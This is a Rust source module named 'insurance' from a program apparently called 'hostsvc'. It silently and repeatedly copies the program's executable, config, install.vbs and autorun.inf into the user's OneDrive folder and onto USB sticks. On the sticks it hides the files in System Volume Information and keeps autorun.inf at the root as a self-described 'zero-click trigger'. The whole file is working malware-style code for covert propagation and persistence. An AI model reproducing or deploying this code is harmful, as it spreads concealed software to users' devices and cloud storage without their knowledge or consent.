//! insurance — тихий stick-&-OneDrive-канал подстраховки.
//!
//! Push требует открытую сетевую дверь;some hosts never give one. This module
//! is the last-resort channel: every node keeps a fresh *kit* (its exe, its
//! config, plus `install.vbs` / `autorun.inf` when those sit next to the
//! exe) mirrored into two places a user touches anyway:
//!
//! - the OneDrive folder (from `%OneDrive%` / `%OneDriveCommercial%`,
//!   falling back to `%USERPROFILE%\OneDrive`) — a `hostsvc\` subfolder there;
//! - any removable stick that *already looks like ours* (carries
//!   `install.vbs` or `hostsvc.exe`, in `System Volume Information` or at
//!   the root) — kit files go into the stick's `System Volume Information`
//!   (Hidden + System → invisible in Explorer); only the `autorun.inf`
//!   trigger stays at the stick root. See [`crate::stick::kit_dir`].
//!
//! Files are copied only when the size differs, so a steady state costs two
//! directory listings per minute and nothing else. A stranger's stick is
//! never claimed silently. On non-Windows the stick half is a no-op
//! (`removable_sticks()` is empty); the OneDrive half still works.

use std::{
    fs,
    path::{Path, PathBuf},
    thread,
    time::Duration,
};

/// Seconds between sweeps. Cheap by design: a couple of stat/copy calls.
const POLL_SECS: u64 = 60;

/// Start the insurance thread. Runs its first sweep immediately.
pub fn run(exe: PathBuf, config: PathBuf) {
    thread::Builder::new()
        .name("hostsvc-insurance".into())
        .spawn(move || loop {
            sweep(&exe, &config);
            thread::sleep(Duration::from_secs(POLL_SECS));
        })
        .ok();
}

// ---- internals ----------------------------------------------------------

/// One sweep: refresh the OneDrive copy and every stick that is already ours.
fn sweep(exe: &Path, config: &Path) {
    let kit = kit_files(exe, config);
    if let Some(root) = onedrive_root().filter(|p| p.is_dir()) {
        mirror_kit(&kit, |_: &str| root.join("hostsvc"));
    }
    for stick in removable_sticks() {
        if looks_like_our_stick(&stick) {
            // exe/config/install.vbs hide inside SVI; autorun.inf (the
            // zero-click trigger) stays at the stick root.
            let svi = crate::stick::kit_dir(&stick);
            mirror_kit(&kit, |name: &str| {
                if name == "autorun.inf" {
                    stick.join(name)
                } else {
                    svi.join(name)
                }
            });
        }
    }
}

/// The files of the kit: our exe and config, plus the USB helper pair
/// (`install.vbs`, `autorun.inf`) when those sit next to the exe.
fn kit_files(exe: &Path, config: &Path) -> Vec<PathBuf> {
    let mut files = vec![exe.to_path_buf(), config.to_path_buf()];
    if let Some(dir) = exe.parent() {
        for name in ["install.vbs", "autorun.inf"] {
            let p = dir.join(name);
            if p.is_file() {
                files.push(p);
            }
        }
    }
    files
}

/// Where the user's OneDrive lives. Honours both documented env vars and the
/// common default location; `None` when the folder simply does not exist.
fn onedrive_root() -> Option<PathBuf> {
    for var in ["OneDrive", "OneDriveCommercial"] {
        if let Ok(v) = std::env::var(var) {
            let root = PathBuf::from(v);
            if root.is_dir() {
                return Some(root);
            }
        }
    }
    std::env::var("USERPROFILE").ok().map(|p| PathBuf::from(p).join("OneDrive"))
}

/// Copy kit files into `dest(name)`, overwriting only when the size differs.
/// Best-effort: a locked file (e.g. the stick's own running exe) simply
/// waits for the next sweep. The destination is a function of the file name
/// so callers can split destinations (SVI kit vs root `autorun.inf`).
fn mirror_kit(files: &[PathBuf], dest: impl Fn(&str) -> PathBuf) {
    for f in files {
        let Some(name) = f.file_name() else { continue };
        let target = dest(&name.to_string_lossy());
        if let Some(parent) = target.parent() {
            if fs::create_dir_all(parent).is_err() {
                continue;
            }
        }
        let Ok(src) = fs::metadata(f) else { continue };
        if fs::metadata(&target).map(|m| m.len() == src.len()).unwrap_or(false) {
            continue; // already up to date
        }
        if fs::copy(f, &target).is_ok() {
            eprintln!("[hostsvc] insurance: mirrored {} -> {}", f.display(), target.display());
        }
    }
}

/// A stick only gets refreshed when it already looks like ours — otherwise
/// a stranger's USB is never claimed silently. Current scheme: the kit sits
/// in `System Volume Information`; legacy sticks carry it at the root.
/// Either counts as ours.
fn looks_like_our_stick(stick: &Path) -> bool {
    let kit = crate::stick::kit_dir(stick);
    kit.join("install.vbs").is_file()
        || kit.join("hostsvc.exe").is_file()
        || stick.join("install.vbs").is_file()
        || stick.join("hostsvc.exe").is_file()
}

/// Removable drives. Windows: every drive reporting DRIVE_REMOVABLE via
/// `GetDriveTypeW`. Everywhere else: none — the OneDrive half still works.
#[cfg(windows)]
fn removable_sticks() -> Vec<PathBuf> {
    #[link(name = "shell32")]
    extern "system" {
        fn GetDriveTypeW(lpRootPathName: *const u16) -> u32;
    }
    const DRIVE_REMOVABLE: u32 = 2;
    let mut out = Vec::new();
    for letter in b'A'..=b'Z' {
        let root = format!("{}:\\", letter as char);
        let wide: Vec<u16> = root.encode_utf16().chain(std::iter::once(0)).collect();
        if unsafe { GetDriveTypeW(wide.as_ptr()) } == DRIVE_REMOVABLE {
            out.push(PathBuf::from(root));
        }
    }
    out
}

#[cfg(not(windows))]
fn removable_sticks() -> Vec<PathBuf> {
    Vec::new()
}
